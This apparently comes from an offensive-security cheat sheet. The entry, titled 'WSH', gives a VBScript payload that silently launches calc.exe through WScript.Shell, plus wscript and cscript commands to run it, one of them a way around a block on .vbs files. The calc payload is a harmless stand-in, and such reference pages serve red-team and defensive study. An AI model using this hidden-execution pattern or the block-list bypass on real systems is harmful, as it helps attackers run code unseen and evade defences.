---
name: "WSH"
url: ""
tagline: "Wsh payload"
order: 10
added: 2022-10-05
---

**Creating payload:** 

```vbs
Set shell = WScript.CreateObject("Wscript.Shell")
shell.Run("C:\Windows\System32\calc.exe " & WScript.ScriptFullName),0,True
```

**Execute:** 

```bash
wscript payload.vbs
cscript.exe payload.vbs
wscript /e:VBScript payload.txt //If .vbs files are blacklisted
```
